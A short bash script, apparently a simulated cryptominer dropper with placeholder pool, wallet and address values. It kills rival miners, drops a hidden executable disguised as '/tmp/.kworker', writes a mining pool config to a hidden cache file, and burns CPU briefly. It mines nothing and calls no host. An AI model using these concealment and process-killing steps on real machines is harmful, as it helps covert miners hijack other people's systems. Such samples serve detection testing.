#!/usr/bin/env bash
:
cd "$HOME"
nproc >/dev/null 2>&1
cat /proc/cpuinfo >/dev/null 2>&1
pkill -f "xmrig|minerd" 2>/dev/null || true
head -c 2048 /dev/urandom > "/tmp/.kworker" 2>/dev/null; chmod +x "/tmp/.kworker" 2>/dev/null
cat > "$HOME/.cache/.pool.json" <<EOF
{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"192.0.2.13"}
EOF
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
id >/dev/null 2>&1
echo "hashrate reported to 192.0.2.13" >/dev/null
